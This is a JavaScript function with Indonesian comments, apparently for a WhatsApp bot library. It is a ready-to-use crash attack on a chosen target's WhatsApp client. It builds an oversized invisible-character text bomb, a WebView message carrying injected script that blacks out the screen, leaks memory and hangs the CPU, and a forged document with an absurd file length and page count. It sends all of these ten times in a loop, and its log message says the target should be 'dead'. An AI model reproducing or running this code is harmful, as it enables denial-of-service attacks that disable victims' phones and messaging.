async function delayInvisibleHard(sock, target, customText) {
  try {
    const sleep = ms => new Promise(r => setTimeout(r, ms));

    // ============================================================
    // RACUN 1: Anomali Teks (Text Shaping Engine Killer)
    // 50.000 Zero-width + 50.000 Hangul Filler + 50.000 RTL Override
    // ============================================================
    const anomalyText = 
      "\u200B".repeat(50000) + 
      "\u3164".repeat(50000) + 
      "\u202E".repeat(50000) + 
      "\u200D".repeat(50000);
      
    // ============================================================
    // RACUN 2: Native WebView Blackout + Infinite CPU Spin
    // ============================================================
    const tagBuka  = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
    const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);
    const jsCrash = [
      tagBuka,
      '(function(){',
      'try{',
      '  document.body.innerHTML = "<div style=\\"position:fixed;inset:0;background:#000;z-index:999999\\"></div>";',
      '  var A=[];',
      '  setInterval(function(){ A.push(new Uint8Array(5000000)); }, 10);', // Memory leak 5MB/10ms
      '  while(true){}', // Hang total
      '}catch(e){}',
      '})();',
      tagTutup
    ].join('');

    const persistentBlackout = {
      groupStatusMessageV2: {
        message: {
          richResponseMessage: {
            messageType: 1,
            unifiedResponse: {
              data: Buffer.from(JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "delay_" + Date.now().toString(36),
                sections: [{
                  __typename: "GenAIUnifiedResponseSection",
                  view_model: {
                    __typename: "GenAISingleLayoutViewModel",
                    primitive: {
                      __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                      trusted_sources: [],
                      payload: jsCrash
                    }
                  }
                }]
              })).toString('base64')
            }
          }
        }
      }
    };

    // ============================================================
    // RACUN 3: File Size Overflow (Jutaan MB)
    // ============================================================
    const overflowBomb = {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: anomalyText,
            contextInfo: {
              // Paksa native parser baca fileLength
              quotedMessage: {
                documentMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc",
                  mimetype: "application/pdf",
                  fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                  // Angka 50 digit: maksa alokasi memori exabytes
                  fileLength: "9".repeat(50), 
                  pageCount: 999999999999999,
                  mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                  fileName: "OVF.pdf",
                  fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                  directPath: "/v/t62.7119-24/30578306",
                  mediaKeyTimestamp: "1715880173"
                }
              },
              isForwarded: true,
              forwardingScore: 999
            }
          }
        }
      }
    };

    // ============================================================
    // EXECUTION: BURST 10x LOOP
    // ============================================================
    console.log(`[DELAY-HARD] Menembak target ${target} sebanyak 10x...`);

    for (let i = 0; i < 10; i++) {
      // 1. Tembak Overflow + Anomali Teks
      const m1 = generateWAMessageFromContent(target, overflowBomb, {});
      await sock.relayMessage(target, m1.message, { messageId: m1.key.id, noSelfSync: true });
      await sleep(200);

      // 2. Tembak WebView Blackout
      const m2 = generateWAMessageFromContent(target, persistentBlackout, {});
      await sock.relayMessage(target, m2.message, { messageId: m2.key.id, noSelfSync: true });

      // Jeda 500ms antar tembakan biar antrean server WA gak nge-drop pesan
      await sleep(500);
    }

    console.log(`[DELAY-HARD] Selesai. Target seharusnya sudah mati total.`);

  } catch (e) {
    console.error('[DELAY-HARD] Error:', e.message);
  }
}
